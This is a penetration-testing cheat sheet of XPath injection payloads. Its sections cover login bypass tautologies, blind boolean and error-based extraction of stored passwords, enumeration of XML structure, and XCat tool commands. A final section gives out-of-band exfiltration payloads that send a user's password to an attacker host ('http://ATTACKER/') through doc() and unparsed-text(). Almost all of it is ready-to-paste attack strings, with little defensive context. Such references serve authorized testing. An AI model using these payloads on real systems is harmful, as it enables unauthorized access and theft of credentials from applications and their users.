---
title: "XPath Injection Cheat Sheet: Auth Bypass and Blind Extraction"
description: >-
  XPath injection payloads for login bypass, blind boolean extraction, error-based testing and discovery of XML document nodes and structure.
icon: sitemap
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# XPath Injection

## XPath Injection — Predicates & Boolean Queries

{% hint style="info" %}
**What is XPath Injection?**

XPath injection occurs when input becomes part of an XPath expression rather than a literal value. It can change which XML nodes match a query or expose document structure through boolean results. Quote style, XML namespaces, expression version, and the application's response handling determine which probes are meaningful.
{% endhint %}

<details open>

<summary>Authentication Bypass</summary>

{% code title="Unquoted/single-quote string context; login forms backed by XML user stores" overflow="wrap" %}
```text
' or '1'='1
```
{% endcode %}

{% code title="Use when &#x27;1&#x27;=&#x27;1 breaks on the trailing quote in the password predicate" overflow="wrap" %}
```text
' or 1=1 or ''='
```
{% endcode %}

{% code title="When you want a specific known username rather than the first node" overflow="wrap" %}
```text
admin' or '1'='1
```
{% endcode %}

{% code title="Filtered-keyword WAFs that block 1=1 but allow position()" overflow="wrap" %}
```text
' or position()=1 or ''='
```
{% endcode %}

{% code title="Alternative tautology when value-based comparisons are sanitized" overflow="wrap" %}
```text
x' or name()='username' or 'x'='y
```
{% endcode %}

{% code title="Double-quoted string context" overflow="wrap" %}
```text
") or ("1"="1
```
{% endcode %}

</details>

<details open>

<summary>Boolean-Based Blind</summary>

{% code title="Blind injection where only true/false behavior is observable" overflow="wrap" %}
```text
' and string-length(//user[1]/password)>10 and ''='
```
{% endcode %}

{% code title="XPath substring() is 1-indexed; loop position 1..length" overflow="wrap" %}
```text
' and substring(//user[1]/password,1,1)='a' and ''='
```
{% endcode %}

{% code title="Faster blind extraction via ordinal comparison" overflow="wrap" %}
```text
' and substring(//user[1]/password,1,1)>'m' and ''='
```
{% endcode %}

{% code title="Node-count oracle for enumeration sizing" overflow="wrap" %}
```text
' and count(//user)=3 and ''='
```
{% endcode %}

{% code title="When substring() is blocked but starts-with() is allowed" overflow="wrap" %}
```text
' and starts-with(//user[1]/password,'a') and ''='
```
{% endcode %}

{% code title="Existence checks / dictionary confirmation" overflow="wrap" %}
```text
' and contains(//user[1]/password,'adm') and ''='
```
{% endcode %}

</details>

<details open>

<summary>Error-Based</summary>

{% code title="Detection — verbose error pages" overflow="wrap" %}
```text
'
```
{% endcode %}

{% code title="MySQL &gt;=5.1 — error-based XPath data exfiltration" overflow="wrap" %}
```text
extractvalue(1,concat(0x7e,(//user[1]/password)))
```
{% endcode %}

{% code title="MySQL — alternative to extractvalue; pair with substring() to page long values" overflow="wrap" %}
```text
updatexml(1,concat(0x7e,(SELECT version())),1)
```
{% endcode %}

{% code title="Engines that raise on div-by-zero; conditional error oracle" overflow="wrap" %}
```text
' and count(//*) = 1 and string(1 div 0) and ''='
```
{% endcode %}

{% code title="Reflected/erroring contexts for structure discovery" overflow="wrap" %}
```text
'+substring(name(/*[1]),1,1)+'
```
{% endcode %}

</details>

<details open>

<summary>Node &amp; Structure Enumeration</summary>

{% code title="Blind discovery of the root node name" overflow="wrap" %}
```text
' or name(/*[1])='root' or ''='
```
{% endcode %}

{% code title="Direct-output contexts; structure mapping" overflow="wrap" %}
```text
count(/*)
```
{% endcode %}

{% code title="Attribute discovery via @* axis" overflow="wrap" %}
```text
' and count(/*[1]/*[1]/@*)>0 and ''='
```
{% endcode %}

{% code title="Child-element name enumeration" overflow="wrap" %}
```text
name(//user[1]/*[1])
```
{% endcode %}

{% code title="Keyword-based field hunting across the whole tree" overflow="wrap" %}
```text
' or //*[contains(name(),'pass')] or ''='
```
{% endcode %}

{% code title="Direct-output contexts; filter evasion via long-form axes" overflow="wrap" %}
```text
//user[position()=1]/child::node()
```
{% endcode %}

</details>

<details open>

<summary>XCat &amp; Out-of-Band Exfiltration</summary>

{% code title="Tool: XCat (github.com/orf/xcat) — blind XPath dumping" overflow="wrap" %}
```text
xcat --method GET run "http://TARGET/?node=" true_string:"Welcome"
```
{% endcode %}

{% code title="XPath/XQuery 2.0 engines that permit doc() network access (e.g., Saxon, BaseX)" overflow="wrap" %}
```text
doc(concat('http://ATTACKER/', encode-for-uri(//user[1]/password)))
```
{% endcode %}

{% code title="XQuery 3.x engines; alternative when doc() is restricted" overflow="wrap" %}
```text
unparsed-text(concat('http://ATTACKER/x?d=', //password))
```
{% endcode %}

{% code title="XCat with an OOB-capable XPath 2.0 engine" overflow="wrap" %}
```text
xcat --method GET run "http://TARGET/?q=" true_string:"found" --oob-ip ATTACKER_IP --oob-port 80
```
{% endcode %}

{% code title="Capability detection for XPath 2.0 doc-available()" overflow="wrap" %}
```text
' and doc-available('http://ATTACKER/ping') and ''='
```
{% endcode %}

</details>
